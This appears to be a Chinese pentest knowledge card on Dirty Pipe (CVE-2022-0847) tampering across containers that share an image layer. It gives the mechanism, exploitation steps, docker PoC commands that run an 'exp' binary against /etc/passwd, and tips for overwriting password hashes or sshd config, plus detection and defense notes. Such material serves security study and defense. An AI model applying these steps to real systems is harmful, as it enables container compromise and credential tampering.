---
id: cloud-container-dirtypipe-shared-image-layer-cross-container-file-tamper
title: 同镜像多容器共享只读镜像层页缓存：Dirty Pipe 在一个容器内改写 /etc/passwd，另一个容器读到被篡改内容
type: scenario
domain: cloud
path: cloud/container
technique: dirtypipe-overlay-lower-layer-pagecache-cross-container-tamper
aliases:
- 跨容器篡改
- 镜像层共享篡改
- Dirty Pipe 多容器
- overlay lower layer 页缓存
- u1 改 u2 读
tags:
- cloud
- container
- docker
- dirtypipe
- cve-2022-0847
- overlayfs
- page-cache
- cross-container
cve:
- CVE-2022-0847
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V784
  verified_at: '2026-11-14T20:41:12+08:00'
  notes: 已对照原文与图12核对：u1 ./exp /etc/passwd 4 aaa… 后 u2 cat /etc/passwd 的 root 行被覆盖，原文文字明确 u1 修改 /etc/passwd 使 u2 同步可见；共享镜像 lower 层页缓存是原文结论的机制解释，属合理归纳；未复现；未设 affected_versions。
---

## 一句话结论

Docker 容器镜像由只读 lower 层叠加而成，多个容器从同一镜像启动时复用同一份镜像层文件页缓存；在一个容器内用 Dirty Pipe（CVE-2022-0847）覆写镜像层里的 `/etc/passwd`，另一个容器 `cat /etc/passwd` 会读到被篡改的内容（原文用 u1 改写、u2 读取实证），实现容器到容器的文件篡改。

## 原理

- **镜像层共享**：Docker 镜像是一组重叠的只读层，容器启动时 engine 以 overlay 类联合文件系统把它们合并；同一镜像派生的多个容器默认共享相同的 lower 层文件，不会各自复制一份。
- **页缓存是内核级共享对象**：文件内容在内存中的唯一副本是页缓存页，与 mount namespace、cgroup 无关。两个容器读同一个 lower 层文件时命中同一 `struct page`。
- **Dirty Pipe 改的是页缓存**：`splice()` 把镜像层文件的页挂进管道后，由于 `pipe_buffer.flags` 未初始化而残留 `PIPE_BUF_FLAG_CAN_MERGE`，`write()` 的合并写分支直接把数据写进该页缓存页；写权限与只读层都不是屏障。
- **为什么另一个容器可见**：u2 读同一文件时命中的正是被改写的页，于是看到篡改后的内容；原文演示 u1 执行 `./exp /etc/passwd 4 "aaaa..."` 后，u2 的 `cat /etc/passwd` 中 root 行已被 `aaaa...` 覆盖。
- **边界本质**：篡改只存在页缓存，不落盘、不改镜像 digest；页被回收后从磁盘重读即恢复原内容，因此是「运行期、共享该页的容器」范围的影响。

## 触发条件

- 宿主机内核存在 CVE-2022-0847（Dirty Pipe）。
- 攻击者能在其中一个容器内执行代码并运行 Dirty Pipe 利用程序。
- 受害容器与攻击容器从同一镜像（同一镜像层）启动，且目标文件位于共享 lower 层（未被受害容器 upper 层覆盖、不在独立卷中）。
- 受害容器在页仍被缓存期间读取该文件（原文为 `cat /etc/passwd`）。
- 仅限授权测试。

## 利用步骤

1. 宿主用同一镜像起两个容器：`docker run -itd --name=u1 ubuntu`、`docker run -itd --name=u2 ubuntu`。
2. 把 Dirty Pipe exp 放进 u1：`docker cp exp u1:/`，`docker exec -it u1 /bin/bash` 后 `chmod +x exp`。
3. 在 u1 内覆写共享层文件：`./exp /etc/passwd 4 "aaaaaaaaaaaaaaaaaaaaa"`（从偏移 4 覆盖 root 行，避开首字节约束）。
4. 在 u2 内读取同一文件：`docker exec -it u2 cat /etc/passwd`，root 行已被替换为 `aaaa...`，证明跨容器篡改成立。
5. 现实化利用：把覆盖内容换成等长的 root 密码 hash 或服务配置片段，使受害容器内 su/sshd 等认证或行为受影响；由于无法改变文件长度，只能覆盖已有区间。
6. 测试后重启容器/回收页缓存或重建容器恢复。

## PoC

```bash
# 宿主：同镜像起两个容器
docker run -itd --name=u1 ubuntu
docker run -itd --name=u2 ubuntu
docker cp exp u1:/
docker exec -it u1 /bin/bash -c 'chmod +x /exp && /exp /etc/passwd 4 "aaaaaaaaaaaaaaaaaaaaa"'

# 受害容器读取到被篡改内容
docker exec -it u2 cat /etc/passwd
# rootaaaaaaaaaaaaaaaaaaaaaaain/bash   <- 原 root:x:0:0:... 行被覆盖
```

原文图 12 为 u1 改写、u2 `cat /etc/passwd` 的实测对照。

## 变体与关联

- 与 [[cloud-container-cap-dac-read-search-shocker-open-by-handle-host-file-read]] 的区别：该卡跨 mount namespace 读宿主机文件；本卡是同一镜像层页缓存在容器之间天然共享导致的篡改可见性。
- 与 [[pentest-privilege-escalation-dirtypipe-cve-2022-0847-msf-root]]（本地提权）同一内核漏洞，影响范围从本机扩大到「共享页缓存的其它容器」。
- 变体：目标可换成共享层中的 SUID 程序、`/etc/ssh/sshd_config`、`authorized_keys` 等长度不变的区间；对运行中的受害容器进程，后续访问该页即生效。
- 边界：只影响同镜像/同层且未在 upper 层覆盖该文件的容器；首字节不可写、不能跨页、不能改大小；页缓存回收/容器重建后恢复，属于非持久篡改。

## 检测与防御

- **防御**：升级内核修复 CVE-2022-0847；不同信任级别的容器避免共用镜像层（或使用独立内核运行时/VM 级隔离）；对不可信容器限制可执行文件投放。
- **检测**：运行期对容器内关键文件做完整性校验并与镜像 digest/期望内容比对（页缓存篡改会让「读到的内容」与磁盘层摘要不一致）；监控容器进程对只读文件的 `splice()` 后 `write()` 行为，及跨容器同 inode 内容突变。
